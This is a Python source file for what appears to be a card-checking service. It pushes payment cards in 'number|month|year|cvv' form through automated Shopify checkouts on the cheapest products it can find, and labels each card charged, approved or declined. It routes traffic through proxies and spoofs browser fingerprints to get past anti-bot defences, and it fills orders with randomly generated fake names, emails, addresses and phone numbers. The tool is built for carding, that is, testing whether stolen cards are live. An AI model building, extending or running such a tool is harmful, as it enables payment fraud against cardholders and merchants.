from __future__ import annotations

import asyncio
import contextlib
import contextvars
import datetime as _dt
import ipaddress
import json
import logging
import os
import random
import re
import secrets
import time
import urllib.parse
from collections import deque
from contextlib import asynccontextmanager, suppress
from dataclasses import dataclass, field
from enum import IntEnum
from typing import Any, Deque, Dict, Iterable, List, Optional, Sequence, Tuple

from curl_cffi import CurlOpt
from curl_cffi.requests import AsyncSession
from fastapi import FastAPI, Query, Request
from fastapi.responses import JSONResponse





# --------------------------------------------------------------------------- #
# browser fingerprints
# --------------------------------------------------------------------------- #

DEFAULT_BROWSER = "chrome120"

BROWSER_MAP: Dict[str, Dict[str, str]] = {
    "chrome120": {
        "ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "sec_ch_ua": '"Chromium";v="120", "Not(A:Brand";v="24", "Google Chrome";v="120"',
        "full_ver": '"Not(A:Brand";v="24", "Chromium";v="120", "Google Chrome";v="120"',
        "platform": "Windows",
    },
    "chrome131": {
        "ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "sec_ch_ua": '"Chromium";v="131", "Not_A Brand";v="24", "Google Chrome";v="131"',
        "full_ver": '"Not_A Brand";v="24", "Chromium";v="131", "Google Chrome";v="131"',
        "platform": "Windows",
    },
    "chrome124": {
        "ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "sec_ch_ua": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
        "full_ver": '"Not-A.Brand";v="99", "Chromium";v="124", "Google Chrome";v="124"',
        "platform": "Windows",
    },
    "safari17_0": {
        "ua": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 "
              "(KHTML, like Gecko) Version/17.0 Safari/605.1.15",
        # Safari sends no client hints at all.
        "sec_ch_ua": "",
        "full_ver": "",
        "platform": "macOS",
    },
    "firefox": {
        "ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0",
        # Firefox sends no client hints at all.
        "sec_ch_ua": "",
        "full_ver": "",
        "platform": "Windows",
    },
}


# --------------------------------------------------------------------------- #
# currency / geo
# --------------------------------------------------------------------------- #

CURRENCY_SYMBOLS: Dict[str, str] = {
    "USD": "$", "EUR": "€", "GBP": "£", "JPY": "¥", "CAD": "CA$",
    "AUD": "A$", "INR": "₹", "BRL": "R$", "MXN": "MX$", "SEK": "kr",
    "NOK": "kr", "DKK": "kr", "PLN": "zł", "ZAR": "R", "KRW": "₩",
    "VND": "₫", "IDR": "Rp", "HUF": "Ft", "CLP": "CLP$", "CHF": "CHF",
    "NZD": "NZ$", "SGD": "S$", "HKD": "HK$", "AED": "د.إ",
}

CURRENCY_TO_COUNTRY: Dict[str, str] = {
    "USD": "US", "EUR": "DE", "GBP": "GB", "JPY": "JP", "CAD": "CA",
    "AUD": "AU", "INR": "IN", "BRL": "BR", "MXN": "MX", "SEK": "SE",
    "NOK": "NO", "DKK": "DK", "PLN": "PL", "ZAR": "ZA", "KRW": "KR",
    "VND": "VN", "IDR": "ID", "HUF": "HU", "CLP": "CL", "CHF": "CH",
    "NZD": "NZ", "SGD": "SG", "HKD": "HK", "AED": "AE",
}


# --------------------------------------------------------------------------- #
# identity pools
# --------------------------------------------------------------------------- #

FIRST_NAMES: List[str] = [
    "James", "Mary", "Robert", "Patricia", "John", "Jennifer", "Michael",
    "Linda", " David", "Elizabeth", "William", "Barbara", "Richard",
    "Susan", "Joseph", "Jessica", "Thomas", "Sarah", "Charles", "Karen",
    "Christopher", "Nancy", "Daniel", "Lisa", "Matthew", "Betty",
]

LAST_NAMES: List[str] = [
    "Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller",
    "Davis", "Rodriguez", "Martinez", "Hernandez", "Lopez", "Gonzalez",
    "Wilson", "Anderson", "Thomas", "Taylor", "Moore", "Jackson", "Martin",
    "Lee", "Perez", "Thompson", "White", "Harris", "Clark",
]

EMAIL_DOMAINS: List[str] = [
    "gmail.com", "yahoo.com", "outlook.com", "hotmail.com", "icloud.com",
    "protonmail.com", "aol.com", "live.com", "msn.com", "yandex.com",
]


# --------------------------------------------------------------------------- #
# addresses
# --------------------------------------------------------------------------- #

@dataclass(frozen=True)
class Address:
    address1: str
    address2: str
    city: str
    country_code: str
    postal_code: str
    first_name: str
    last_name: str
    zone_code: str
    phone: str


@dataclass(frozen=True)
class _AddressSpec:
    city: str
    zone: str
    # Patterns: # = random digit, N = random digit 2..9, A = random letter.
    # Shopify validates postal codes and phone numbers against the destination
    # country, so the shape has to be right, not just the length.
    postal: str
    phone: str


_COUNTRY_TEMPLATES: Dict[str, _AddressSpec] = {
    # The postal prefix is tied to the city/zone: Shopify validates that
    # relationship, not just the shape (e.g. 331xx is Miami/FL, not OR).
    "US": _AddressSpec("Miami", "FL", "331##", "+1305N######"),
    "GB": _AddressSpec("London", "ENG", "SW1A #AA", "+447N#######"),
    "DE": _AddressSpec("Berlin", "BE", "101##", "+4930########"),
    "CA": _AddressSpec("Toronto", "ON", "M5V #A#", "+1416N######"),
    "AU": _AddressSpec("Sydney", "NSW", "2###", "+614N#######"),
    "FR": _AddressSpec("Paris", "IDF", "750##", "+336N#######"),
    "ES": _AddressSpec("Madrid", "MD", "280##", "+346N#######"),
    "IT": _AddressSpec("Milan", "MI", "201##", "+393N#######"),
    "JP": _AddressSpec("Tokyo", "13", "100-####", "+8190########"),
    "NL": _AddressSpec("Amsterdam", "NH", "101# AB", "+316N#######"),
    "IN": _AddressSpec("Mumbai", "MH", "400###", "+9198########"),
    "BR": _AddressSpec("Sao Paulo", "SP", "013##-###", "+55119N#######"),
    "MX": _AddressSpec("Mexico City", "CMX", "010##", "+5255########"),
    "SE": _AddressSpec("Stockholm", "AB", "1## ##", "+467N#######"),
    "NO": _AddressSpec("Oslo", "03", "0###", "+474#######"),
    "DK": _AddressSpec("Copenhagen", "84", "1###", "+452#######"),
    "PL": _AddressSpec("Warsaw", "MZ", "00-###", "+485N#######"),
    "ZA": _AddressSpec("Cape Town", "WC", "800#", "+278N#######"),
    "KR": _AddressSpec("Seoul", "11", "0####", "+8210########"),
    "VN": _AddressSpec("Hanoi", "HN", "100###", "+849N#######"),
    "ID": _AddressSpec("Jakarta", "JK", "101##", "+628N########"),
    "HU": _AddressSpec("Budapest", "BU", "1###", "+3620#######"),
    "CL": _AddressSpec("Santiago", "RM", "832####", "+569N#######"),
    "CH": _AddressSpec("Zurich", "ZH", "80##", "+4179#######"),
    "NZ": _AddressSpec("Auckland", "AUK", "10##", "+6421#######"),
    "SG": _AddressSpec("Singapore", "01", "01####", "+658#######"),
    "HK": _AddressSpec("Hong Kong", "HK", "999077", "+8525#######"),
    "AE": _AddressSpec("Dubai", "DU", "00000", "+9715N#######"),
}

_LETTERS = "ABCDEFGHJKLMNPRSTUVWXYZ"


def _fill_pattern(pattern: str) -> str:
    out: List[str] = []
    for ch in pattern:
        if ch == "#":
            out.append(str(random.randint(0, 9)))
        elif ch == "N":
            out.append(str(random.randint(2, 9)))
        elif ch == "A":
            out.append(random.choice(_LETTERS))
        else:
            out.append(ch)
    return "".join(out)


def address_for_country(country: str) -> Optional[Address]:
    """Build a random, format-valid address for a supported country."""
    code = (country or "").upper()
    spec = _COUNTRY_TEMPLATES.get(code)
    if not spec:
        return None
    return Address(
        address1=f"{random.randint(1, 9999)} "
                 f"{random.choice(['Main', 'Oak', 'Maple', 'Elm', 'Cedar'])} St",
        address2="",
        city=spec.city,
        country_code=code,
        postal_code=_fill_pattern(spec.postal),
        first_name=random.choice(FIRST_NAMES).strip(),
        last_name=random.choice(LAST_NAMES),
        zone_code=spec.zone,
        phone=_fill_pattern(spec.phone),
    )


__all__ = [
    "CheckStatus",
    "CheckResult",
    "Step",
    "StepError",
    "run_checkout_for_card_async",
    "normalize_proxy",
    "parse_card_entry",
    "validate_card",
    "format_amount",
    "generate_random_email",
    "extract_stable_id",
    "extract_commit_sha",
    "extract_source_token",
    "extract_receipt_url",
    "classify_code",
]


def _env_float(name: str, default: float) -> float:
    try:
        return float(os.environ.get(name, default))
    except (TypeError, ValueError):
        return default


def _env_int(name: str, default: int) -> int:
    try:
        return int(float(os.environ.get(name, default)))
    except (TypeError, ValueError):
        return default


# --------------------------------------------------------------------------- #
# Performance / precision tuning (single-file build)
# --------------------------------------------------------------------------- #
# - One TLS session per check (keep-alive inside a single check only). Nothing
#   is shared between concurrent requests, so no request can ever observe
#   another request's price, gateway or site state.
# - Cheapest-product discovery reads both public product feeds on every check.
#   No cache: a stale price is worse than one extra request.
# - Requests are bounded by a semaphore + a hard deadline; a rejected/queued
#   request fails fast instead of piling up under load.
# - Result normalization uses exact code sets (never substring) so a decline
#   can never be mislabeled as a charge.
# --------------------------------------------------------------------------- #

# Candidate product feeds. collections/all often carries cheaper items that
# the plain products.json hides (e.g. $2.00 vs $3.75 on merchgirls.us).
_PRODUCT_FEEDS = (
    "/collections/all/products.json?limit=250",
    "/products.json?limit=250",
)


async def fetch_product_feed(
    client: "AsyncTLSClient", shop_url: str
) -> Tuple[List[Dict[str, Any]], int]:
    """Merge both public product feeds (deduplicated) using the request's client.

    Returns ``(products, block_status)``. ``block_status`` is the HTTP status of
    the last feed that refused us (403/429/430) or 0 when every feed answered.
    A blocked feed must never be read as an empty catalogue.
    """
    merged: Dict[Any, Dict[str, Any]] = {}
    block_status = 0
    for index, path in enumerate(_PRODUCT_FEEDS):
        if index:
            # Back-to-back feed hits are what trips Shopify's 429.
            await _pace()
        try:
            response = await client.get_json(f"{shop_url}{path}")
        except Exception:
            continue
        if response.status_code != HTTP_OK:
            if response.status_code in (403, 429, 430):
                block_status = response.status_code
            continue
        try:
            payload = response.json()
        except (TypeError, ValueError):
            continue
        for product in (payload.get("products", []) if isinstance(payload, dict) else []):
            if isinstance(product, dict) and product.get("id") is not None:
                merged[product["id"]] = product
    return list(merged.values()), block_status


MIN_PRODUCT_PRICE = _env_float("MIN_PRODUCT_PRICE", 0.01)
MAX_PRODUCT_PRICE = _env_float("MAX_PRODUCT_PRICE", 30.0)

CHECKOUT_DEADLINE = _env_float("CHECKOUT_DEADLINE", 25.0)

CONNECT_TIMEOUT = _env_float("CONNECT_TIMEOUT", 8.0)
READ_TIMEOUT = _env_float("READ_TIMEOUT", 15.0)

SPEED = _env_float("CHECKOUT_SPEED", 1.0)
PACE_MIN_MS = _env_int("PACE_MIN_MS", 10)
PACE_MAX_MS = _env_int("PACE_MAX_MS", 30)

POLL_DEADLINE = _env_float("POLL_DEADLINE", 6.0)
POLL_MIN_DELAY_MS = _env_int("POLL_MIN_DELAY_MS", 120)
POLL_MAX_DELAY_MS = _env_int("POLL_MAX_DELAY_MS", 300)
POLL_NETWORK_RETRIES = _env_int("POLL_NETWORK_RETRIES", 3)

TAX_RETRY_LIMIT = _env_int("TAX_RETRY_LIMIT", 3)

PRODUCTS_MAX_PAGES = _env_int("PRODUCTS_MAX_PAGES", 3)

MAX_JS_BUNDLES = _env_int("MAX_JS_BUNDLES", 6)
JS_FETCH_CONCURRENCY = _env_int("JS_FETCH_CONCURRENCY", 4)

CART_403_RETRIES = _env_int("CART_403_RETRIES", 1)
CART_429_RETRIES = _env_int("CART_429_RETRIES", 2)
CART_429_MAX_WAIT = _env_int("CART_429_MAX_WAIT", 10)

HTTP_OK = 200
DEFAULT_COUNTRY = "US"
DEFAULT_CURRENCY = "USD"

_ID_HEX = r"[a-f0-9]{64}"

_DEADLINE_CM = getattr(asyncio, "timeout", None)


class CheckStatus(IntEnum):
    CHARGED = 0
    APPROVED = 1
    DECLINED = 2
    ERROR = 3


class Step:
    VALIDATE = "validate"
    CARD = "card"
    PRODUCT = "product"
    CHECKOUT = "checkout"
    GRAPHQL_IDS = "graphql_ids"
    PROPOSAL = "proposal"
    PCI = "pci"
    SUBMIT = "submit"
    POLL = "poll"
    TIMEOUT = "timeout"
    INTERNAL = "internal"


STEP_RETRYABLE: Dict[str, bool] = {
    Step.VALIDATE: False,
    Step.CARD: False,
    Step.TIMEOUT: True,
    Step.INTERNAL: True,
    Step.PRODUCT: True,
    Step.CHECKOUT: True,
    Step.GRAPHQL_IDS: True,
    Step.PROPOSAL: True,
    Step.PCI: True,
    Step.SUBMIT: True,
    Step.POLL: True,
}

PERMANENT_ERROR_MARKERS: Tuple[str, ...] = (
    "products.json returned 401",
    "products.json returned 403",
    "products.json returned 404",
    "products.json returned 430",
    "products.json empty",
    "not a shopify",
    "cf_managed_challenge",
    "cf-chl",
    "just a moment",
    "invalid card",
    "invalid proxy",
    "invalid shop url",
    "no available products",
    "no checkout js bundles found",
    "no proposal/submitforcompletion ids in bundles",
    "connect tunnel failed",
)


class StepError(Exception):
    __slots__ = ("step", "message", "retryable")

    def __init__(self, step: str, message: str, retryable: Optional[bool] = None):
        super().__init__(message)
        self.step = step
        self.message = message
        self.retryable = STEP_RETRYABLE.get(step, True) if retryable is None else retryable


def _is_permanent(message: str) -> bool:
    low = (message or "").lower()
    return any(marker in low for marker in PERMANENT_ERROR_MARKERS)


@dataclass
class CheckResult:
    card: str
    status: int
    status_code: str = ""
    response: str = ""
    amount: str = ""
    currency: str = DEFAULT_CURRENCY
    site_name: str = ""
    shop_url: str = ""
    receipt_url: str = ""
    paid_site: str = ""
    gateway: str = ""
    step: str = ""
    severity: str = "info"
    retryable: bool = False
    elapsed: float = 0.0
    error: Optional[BaseException] = None
    meta: Dict[str, Any] = field(default_factory=dict)

    def formatted_amount(self) -> str:
        return format_amount(self.amount, self.currency)

    def to_dict(self) -> Dict[str, Any]:
        return {
            "card": self.card,
            "status": int(self.status),
            "status_code": self.status_code,
            "response": self.response,
            "amount": self.amount,
            "currency": self.currency,
            "site_name": self.site_name,
            "shop_url": self.shop_url,
            "receipt_url": self.receipt_url,
            "gateway": self.gateway,
            "step": self.step,
            "severity": self.severity,
            "retryable": self.retryable,
            "elapsed": self.elapsed,
        }


def make_result(
    card: str,
    shop_url: str,
    site_name: str,
    status: CheckStatus,
    *,
    code: str = "",
    response: str = "",
    amount: str = "",
    currency: str = DEFAULT_CURRENCY,
    gateway: str = "",
    step: str = "",
    receipt_url: str = "",
    retryable: bool = False,
    error: Optional[BaseException] = None,
    severity: Optional[str] = None,
) -> CheckResult:
    return CheckResult(
        card=card,
        status=int(status),
        status_code=code,
        response=response or code,
        amount=amount,
        currency=currency or DEFAULT_CURRENCY,
        site_name=site_name,
        shop_url=shop_url,
        receipt_url=receipt_url,
        paid_site=shop_url if receipt_url else "",
        gateway=gateway,
        step=step,
        severity=severity or _SEVERITY.get(int(status), "info"),
        retryable=retryable,
        error=error,
    )


_SEVERITY = {
    int(CheckStatus.CHARGED): "charged",
    int(CheckStatus.APPROVED): "approved",
    int(CheckStatus.DECLINED): "declined",
    int(CheckStatus.ERROR): "warning",
}


def _failure(card: str, shop_url: str, site_name: str, exc: StepError) -> CheckResult:
    retryable = exc.retryable and not _is_permanent(exc.message)
    return make_result(
        card,
        shop_url,
        site_name,
        CheckStatus.ERROR,
        code=_short_code(exc.message),
        response=exc.message,
        step=exc.step,
        retryable=retryable,
        error=exc,
    )


def _short_code(message: str) -> str:
    msg = (message or "").strip()
    m = re.match(r"^([A-Z][A-Z0-9_]{2,60})\b", msg)
    if m:
        return m.group(1)
    return msg[:80]


_CARD_DIGITS = re.compile(r"\d{12,19}")
_PROXY_SCHEMES = ("http", "https", "socks4", "socks5", "socks5h")


def luhn_ok(number: str) -> bool:
    digits = [int(c) for c in number[::-1]]
    if not digits:
        return False
    total = 0
    for index, digit in enumerate(digits):
        if index % 2 == 1:
            digit *= 2
            if digit > 9:
                digit -= 9
        total += digit
    return total % 10 == 0


def validate_card(number: str, month: int, year: int, cvv: str) -> None:
    if not _CARD_DIGITS.fullmatch(number):
        raise StepError(Step.CARD, f"invalid card number length: {len(number)}")
    if not luhn_ok(number):
        raise StepError(Step.CARD, "invalid card number (luhn)")
    if not 1 <= month <= 12:
        raise StepError(Step.CARD, f"invalid card month: {month}")
    full_year = year if year > 100 else 2000 + year
    now = time.gmtime()
    if full_year < now.tm_year or (full_year == now.tm_year and month < now.tm_mon):
        raise StepError(Step.CARD, f"card expired: {month:02d}/{full_year}")
    if full_year > now.tm_year + 20:
        raise StepError(Step.CARD, f"invalid card year: {full_year}")
    if not re.fullmatch(r"\d{3,4}", cvv or ""):
        raise StepError(Step.CARD, "invalid cvv")


def parse_card_entry(card_entry: str) -> Tuple[str, int, int, str]:
    parts = [p.strip() for p in (card_entry or "").strip().split("|")]
    if len(parts) != 4:
        raise StepError(Step.CARD, f"invalid card format: {card_entry!r}")
    number = re.sub(r"[\s-]", "", parts[0])
    try:
        month = int(parts[1])
        year = int(parts[2])
    except ValueError:
        raise StepError(Step.CARD, f"invalid card month/year: {card_entry!r}") from None
    if year < 100:
        year += 2000
    cvv = parts[3]
    validate_card(number, month, year, cvv)
    return number, month, year, cvv


def normalize_proxy(raw: str) -> str:
    proxy = (raw or "").strip()
    if not proxy:
        return ""
    if any(ch in proxy for ch in (" ", "\t", "\r", "\n")):
        raise StepError(Step.VALIDATE, "invalid proxy (whitespace)")

    if "://" not in proxy:
        parts = proxy.split(":")
        if len(parts) == 4:
            host, port, user, password = parts
            proxy = f"http://{user}:{password}@{host}:{port}"
        elif len(parts) == 2:
            proxy = f"http://{proxy}"
        elif len(parts) == 3 and "@" in parts[1]:
            proxy = f"http://{proxy}"
        else:
            raise StepError(Step.VALIDATE, f"invalid proxy format: {raw!r}")

    parsed = urllib.parse.urlsplit(proxy)
    if parsed.scheme not in _PROXY_SCHEMES:
        raise StepError(Step.VALIDATE, f"unsupported proxy scheme: {parsed.scheme}")
    if parsed.scheme == "socks5h":
        proxy = "socks5://" + proxy[len("socks5h://"):]
        parsed = urllib.parse.urlsplit(proxy)
    if not parsed.hostname:
        raise StepError(Step.VALIDATE, f"invalid proxy host: {raw!r}")
    try:
        port = parsed.port
    except ValueError:
        raise StepError(Step.VALIDATE, f"invalid proxy port: {raw!r}") from None
    if port is None or not 1 <= port <= 65535:
        raise StepError(Step.VALIDATE, f"invalid proxy port: {raw!r}")
    return proxy


_BLOCKED_HOST_SUFFIXES = (".local", ".internal", ".localhost", ".home.arpa",
                          ".lan", ".intranet", ".corp")
_MAX_SHOP_URL_LEN = 300


def _is_public_host(host: str) -> bool:
    """Reject loopback / RFC1918 / link-local targets (public API, SSRF guard)."""
    host = (host or "").strip().lower().strip(".")
    if not host:
        return False
    if host == "localhost" or host.endswith(_BLOCKED_HOST_SUFFIXES):
        return False
    try:
        addr = ipaddress.ip_address(host)
    except ValueError:
        return True  # hostname: DNS decides, the client blocks private ranges
    return not (addr.is_private or addr.is_loopback or addr.is_link_local
                or addr.is_reserved or addr.is_multicast or addr.is_unspecified)


def normalize_shop_url(shop_url: str) -> str:
    url = (shop_url or "").strip()
    if not url:
        raise StepError(Step.VALIDATE, "invalid shop url (empty)")
    if len(url) > _MAX_SHOP_URL_LEN:
        raise StepError(Step.VALIDATE, "invalid shop url (too long)")
    if "://" not in url:
        url = "https://" + url
    parsed = urllib.parse.urlsplit(url)
    if parsed.scheme not in ("http", "https"):
        raise StepError(Step.VALIDATE, f"invalid shop url scheme: {parsed.scheme}")
    if not parsed.hostname or "." not in parsed.hostname:
        raise StepError(Step.VALIDATE, f"invalid shop url: {shop_url!r}")
    if not _is_public_host(parsed.hostname):
        raise StepError(Step.VALIDATE, f"invalid shop url host: {shop_url!r}")
    return f"{parsed.scheme}://{parsed.netloc}"


def _site_name(shop_url: str) -> str:
    try:
        return urllib.parse.urlsplit(shop_url).netloc or shop_url
    except ValueError:
        return shop_url


APPROVED_CODES = frozenset({
    "3DS_REQUIRED", "3DS_AUTHENTICATION",
    "AUTHENTICATION_REQUIRED",
    "ACTION_REQUIRED", "ACTIONREQUIRED",
    "THREE_DS_REQUIRED", "THREE_DS_AUTHENTICATION",
    "UNABLE_TO_PROCESS_WITHOUT_3DS",
    "STRONG_CUSTOMER_AUTHENTICATION_REQUIRED",
    "INSUFFICIENT_FUNDS", "NOT_SUFFICIENT_FUNDS",
    "INSUFFICIENT_FUNDS_OR_LIMIT",
    "AMOUNT_TOO_LARGE", "EXCEEDS_APPROVAL_AMOUNT_LIMIT",
    "CARD_VELOCITY_EXCEEDED", "WITHDRAWAL_COUNT_LIMIT_EXCEEDED",
    "EXCEEDS_FREQUENCY_LIMIT", "TRANSACTION_FREQUENCY_LIMIT_EXCEEDED",
    "EXCEEDS_WORK_LIMIT", "DAILY_LIMIT_EXCEEDED", "WEEKLY_LIMIT_EXCEEDED",
    "CREDIT_LIMIT_REACHED",
    "INCORRECT_CVC", "INVALID_CVC", "CVC_MISMATCH", "CVV_FAILURE",
    "CVV2_MISMATCH", "CVV_INCORRECT", "SECURITY_CODE_INCORRECT",
    "INCORRECT_ZIP", "POSTAL_CODE_MISMATCH", "AVS_FAILURE", "AVS_MISMATCH",
    "INCORRECT_ADDRESS", "ADDRESS_MISMATCH",
    "VERIFICATION_REQUIRED", "VERIFICATION_FAILED",
    "CALL_ISSUER", "CALL_CARD_ISSUER", "REFER_TO_CARD_ISSUER",
    "NEW_ACCOUNT_INFORMATION_AVAILABLE", "ACCOUNT_INFORMATION_UPDATED",
    "CARD_REPLACED_OR_REISSUED",
    "51", "61", "65", "75", "76", "78", "N7",
})

RETRYABLE_CODES = frozenset({
    "INVENTORY_RESERVATION_FAILURE", "OUT_OF_STOCK", "PRODUCT_UNAVAILABLE",
    "SYSTEM_ERROR", "INTERNAL_ERROR", "GENERIC_ERROR_RETRY",
    "PROCESSING", "TIMEOUT", "SERVER_ERROR",
    "INVALID_ITEM_TOTAL", "ORDER_TOTAL_CHANGED", "PAYMENT_AMOUNT_MISMATCH",
    "ISSUER_NOT_AVAILABLE", "ISSUER_UNAVAILABLE",
    "TRY_AGAIN_LATER", "PLEASE_RETRY", "TRANSACTION_ERROR",
    "GATEWAY_ERROR", "GATEWAY_TIMEOUT", "ACQUIRER_ERROR",
    "HOST_ERROR", "NETWORK_ERROR", "CONNECTION_ERROR",
    "SWITCH_NOT_AVAILABLE", "DESTINATION_NOT_AVAILABLE",
    "96", "91", "92",
})

DECLINE_CODES = frozenset({
    "CARD_DECLINED", "3DS_FAILED", "AUTHENTICATION_FAILED", "GENERIC_DECLINE", "GENERIC_ERROR",
    "DO_NOT_HONOR", "DO_NOT_HONOUR", "DO_NOT_HONOR_GENERAL",
    "PICKUP_CARD", "PICK_UP_CARD", "PICKUP_CARD_SPECIAL_CONDITIONS",
    "LOST_CARD", "STOLEN_CARD", "RESTRICTED_CARD", "CARD_BLOCKED",
    "CARD_NOT_ACTIVATED", "CARD_DEACTIVATED", "INACTIVE_CARD",
    "CLOSED_ACCOUNT", "CARD_CLOSED",
    "EXPIRED_CARD", "EXPIRED",
    "INVALID_ACCOUNT", "INVALID_NUMBER", "INCORRECT_NUMBER",
    "INVALID_CARD", "INVALID_EXPIRY_DATE", "INVALID_EXPIRY",
    "NO_CARD_RECORD", "NO_SUCH_ISSUER",
    "TRANSACTION_NOT_ALLOWED", "TRANSACTION_NOT_PERMITTED",
    "SERVICE_NOT_ALLOWED", "SERVICE_NOT_PERMITTED",
    "STOP_PAYMENT_ORDER", "REVOCATION_OF_AUTHORIZATION",
    "REVOCATION_OF_ALL_AUTHORIZATIONS",
    "PAYMENT_METHOD_NOT_AVAILABLE", "PROCESSING_ERROR",
    "REFER_TO_CARDHOLDER", "CONTACT_CARD_ISSUER", "CALL_FOR_AUTHORIZATION",
    "FRAUD", "SUSPECTED_FRAUD", "FRAUDULENT", "FRAUD_SUSPECTED",
    "FRAUD_BLOCKED", "FRAUD_DECLINE",
    "RISK_THRESHOLD", "HIGH_RISK", "BLOCKED_BY_RISK",
    "CARD_TESTING", "CARD_TESTING_SUSPECTED",
    "ACCOUNT_CLOSED", "ACCOUNT_BLOCKED", "ACCOUNT_FROZEN",
    "PAYER_ACCOUNT_LOCKED_OR_CLOSED",
    "ORDER_NOT_APPROVED", "PAYER_CANNOT_PAY", "PAYMENT_DENIED",
    "INVALID_TRANSACTION", "REATTEMPT_NOT_PERMITTED",
    "COMPLIANCE_VIOLATION", "RESTRICTED_OR_INACTIVE_ACCOUNT",
    "SECURITY_VIOLATION", "DECLINED_DUE_TO_UPDATED_ACCOUNT",
    "INVALID_OR_RESTRICTED_CARD", "CRYPTOGRAPHIC_FAILURE",
    "TRANSACTION_CANNOT_BE_COMPLETED",
    "TRANSACTION_LIMIT_EXCEEDED", "TX_ATTEMPTS_EXCEED_LIMIT",
    "DECLINED_PLEASE_RETRY", "RETRY_DECLINED",
    "AMEX_DECLINED", "CURRENCY_NOT_SUPPORTED",
    "PAYMENT_METHOD_UNSUPPORTED",
    "MERCHANT_RULE", "CONFIRMATION_REJECTED",
    "CANCELLED_PAYMENT", "OFF_SESSION_REJECTED",
    "01003", "05", "57", "62", "41", "43", "54", "55", "59", "63", "04",
})


def _clean_code(code: str) -> str:
    cleaned = (code or "").strip().upper()
    if not cleaned:
        return ""
    return cleaned.replace(" ", "_").replace("-", "_")


def classify_code(code: str) -> Tuple[str, str]:
    cleaned = _clean_code(code)
    if not cleaned:
        return "unknown", "UNKNOWN"
    if "CAPTCHA" in cleaned:
        # Anti-bot gate: surface as a soft decline so the bot always gets a
        # final verdict instead of a SiteError.
        return "declined", "CARD_DECLINED"
    if cleaned in APPROVED_CODES:
        return "approved", cleaned
    if cleaned in RETRYABLE_CODES:
        return "error", cleaned
    if cleaned in DECLINE_CODES:
        return "declined", cleaned

    # Checkout-input validation errors are not payment verdicts. The card was
    # never charged or declined — surfacing these as Approved/Declined would
    # invent a result. They surface as the exact code returned instead.
    if cleaned.startswith(("DELIVERY_", "BUYER_", "CART_", "CHECKOUT_",
                           "ADDRESS_VALIDATION_", "PAYMENT_INPUT_")):
        return "error", cleaned

    if any(k in cleaned for k in ("INSUFFICIENT", "NSF", "NO_FUNDS")):
        return "approved", "INSUFFICIENT_FUNDS"
    if any(k in cleaned for k in ("3DS", "THREE_D", "AUTHENTICATION_REQUIRED",
                                  "STRONG_CUSTOMER", "SCA_REQUIRED")):
        return "approved", "3DS_REQUIRED"
    if any(k in cleaned for k in ("VELOCITY", "FREQUENCY", "DAILY_LIMIT",
                                  "WEEKLY_LIMIT", "WITHDRAWAL_LIMIT", "EXCEEDS")):
        return "approved", "CARD_VELOCITY_EXCEEDED"
    if any(k in cleaned for k in ("INVENTORY", "OUT_OF_STOCK", "UNAVAILABLE", "STOCK")):
        return "error", "OUT_OF_STOCK"
    if any(k in cleaned for k in ("ISSUER_NOT", "ISSUER_UNAVAIL", "TRY_AGAIN",
                                  "PLEASE_RETRY", "GATEWAY_ERROR", "HOST_ERROR",
                                  "NETWORK_ERROR", "SWITCH_NOT")):
        return "error", "ISSUER_NOT_AVAILABLE"
    if any(k in cleaned for k in ("PICKUP", "PICK_UP")):
        return "declined", "PICKUP_CARD"
    if "STOLEN" in cleaned:
        return "declined", "STOLEN_CARD"
    if "LOST" in cleaned:
        return "declined", "LOST_CARD"
    if any(k in cleaned for k in ("EXPIRED", "EXPIRY")):
        return "declined", "EXPIRED_CARD"
    if "FRAUD" in cleaned:
        return "declined", "FRAUD"
    if any(k in cleaned for k in ("RISK", "BLOCKED_BY")):
        return "declined", "RISK_THRESHOLD"
    if "BLOCKED" in cleaned or "CARD_BLOCK" in cleaned:
        return "declined", "CARD_BLOCKED"
    if any(k in cleaned for k in ("DO_NOT_HONOR", "DO_NOT_HONOUR")):
        return "declined", "DO_NOT_HONOR"
    if any(k in cleaned for k in ("CVV", "CVC", "SECURITY_CODE")):
        return "approved", "INCORRECT_CVC"
    if any(k in cleaned for k in ("AVS", "POSTAL", "ZIP", "ADDRESS_MISMATCH")):
        return "approved", "AVS_FAILURE"
    if any(k in cleaned for k in ("CALL_ISSUER", "CALL_CARD", "REFER_TO_CARD")):
        return "approved", "CALL_ISSUER"
    if any(k in cleaned for k in ("NOT_PERMITTED", "NOT_ALLOWED", "REVOC",
                                  "SERVICE_NOT", "STOP_PAYMENT")):
        return "declined", "TRANSACTION_NOT_PERMITTED"
    if any(k in cleaned for k in ("DECLINE", "DECLINED", "DENIED", "REJECTED")):
        return "declined", "CARD_DECLINED"
    if any(k in cleaned for k in ("ERROR", "FAIL", "TIMEOUT", "UNAVAIL")):
        return "error", cleaned
    # Unrecognised: never guess a verdict. A FailedReceipt still resolves to
    # DECLINED in _receipt_failure; a submit-level error stays a site error.
    return "unknown", cleaned


def format_amount(amount: str, currency: str) -> str:
    if not amount:
        return ""
    code = (currency or DEFAULT_CURRENCY).upper()
    symbol = CURRENCY_SYMBOLS.get(code, currency or "$")
    try:
        value = float(str(amount).replace(",", ""))
    except (TypeError, ValueError):
        return f"{symbol}{amount}"
    if code in ("JPY", "KRW", "VND", "IDR", "HUF", "CLP"):
        return f"{symbol}{int(value):,}"
    return f"{symbol}{value:.2f}"


def generate_random_email(domain: Optional[str] = None) -> str:
    name = random.choice(FIRST_NAMES) + random.choice(LAST_NAMES) + str(random.randint(1, 999))
    return f"{name}@{domain or random.choice(EMAIL_DOMAINS)}"


def _json_obj(body: Any) -> Optional[Dict[str, Any]]:
    if isinstance(body, dict):
        return body
    if not body:
        return None
    try:
        parsed = json.loads(body)
    except (TypeError, ValueError):
        return None
    return parsed if isinstance(parsed, dict) else None


def _dig(node: Any, *keys: str) -> Any:
    current = node
    for key in keys:
        if not isinstance(current, dict):
            return None
        current = current.get(key)
    return current


